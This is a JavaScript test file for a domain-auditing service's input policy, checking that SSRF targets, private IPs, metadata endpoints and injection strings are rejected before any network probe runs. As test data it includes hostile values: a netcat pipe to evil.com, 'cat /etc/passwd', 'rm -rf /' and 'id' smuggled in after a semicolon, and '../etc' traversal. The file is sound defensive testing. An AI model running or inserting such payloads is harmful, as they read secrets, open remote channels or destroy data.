// test/ssrf-policy.test.js — domain lock: pure L0 DomainNamePolicy (SSRF, IP, localhost, injections)
const test = require('node:test');
const assert = require('node:assert/strict');
const { validateDomainName, validateDkimSelector, validateScanTarget } = require('../domains/auditor/domain-policy');
const { shutdown } = require('../assembly');
const { buildTestSystem } = require('./fakes');

test('DomainNamePolicy: blocks localhost, IPv4/IPv6, internal zones, and injections', () => {
  const forbidden = [
    'localhost',
    'sub.localhost',
    '127.0.0.1',
    '192.168.1.1',
    '10.0.0.5',
    '169.254.169.254',
    '2130706433',
    '0x7f000001',
    '::1',
    '[::1]',
    'metadata.google.internal',
    'service.internal',
    'printer.local',
    'router.lan',
    'nas.home',
    'ad.corp',
    '1.0.0.127.in-addr.arpa',
    'intranet',
    'https://github.com',
    'github.com/path',
    'github.com:25',
    'github.com;cat /etc/passwd',
    'github.com | nc evil.com 4444',
    'bad..domain.com',
    '-bad.com',
    'bad-.com',
    '',
    '   ',
  ];

  for (const sample of forbidden) {
    const res = validateDomainName(sample);
    assert.equal(res.ok, false, `expected block for "${sample}"`);
    assert.ok(res.code && res.reason);
  }
});

test('DomainNamePolicy: allows valid public domains, trailing-dot FQDN, punycode, and demo-broken.example', () => {
  const allowed = [
    ['GitHub.COM', 'github.com'],
    ['gmail.com.', 'gmail.com'],
    ['sub.mail.yandex.ru', 'sub.mail.yandex.ru'],
    ['xn--80aswg.xn--p1ai', 'xn--80aswg.xn--p1ai'],
    ['demo-broken.example', 'demo-broken.example'],
  ];

  for (const [input, expected] of allowed) {
    const res = validateDomainName(input);
    assert.equal(res.ok, true, `expected allow for "${input}": ${res.reason}`);
    assert.equal(res.domain, expected);
  }
});

test('DomainNamePolicy: validates DKIM selector and rejects injections', () => {
  assert.equal(validateDkimSelector('').ok, true);
  assert.equal(validateDkimSelector('google').selector, 'google');
  assert.equal(validateDkimSelector('s2026_rsa-1.v2').ok, true);
  assert.equal(validateDkimSelector('bad;rm -rf /').ok, false);
  assert.equal(validateDkimSelector('../etc').ok, false);
  assert.equal(validateScanTarget({ domain: 'github.com', dkimSelector: 'bad selector' }).ok, false);
});

test('Auditor.scanDomain: SSRF domain is rejected BEFORE invoking network probe spy', async () => {
  const { system, probe, ctx } = buildTestSystem();
  try {
    for (const bad of ['localhost', '127.0.0.1', '192.168.0.1', 'metadata.google.internal', 'evil.com;id']) {
      const res = await system.actions['Auditor.scanDomain'].call({ domain: bad }, ctx);
      assert.equal(res.ok, false, `${bad} must be rejected`);
      assert.equal(res.code, 'denied');
    }
    assert.equal(probe.calls.resolveMx.length, 0, 'probe.resolveMx must not be called for SSRF targets');
    assert.equal(probe.calls.resolveTxt.length, 0, 'probe.resolveTxt must not be called for SSRF targets');
    assert.equal(probe.calls.checkStartTls.length, 0, 'probe.checkStartTls must not be called for SSRF targets');
  } finally {
    await shutdown(system);
  }
});
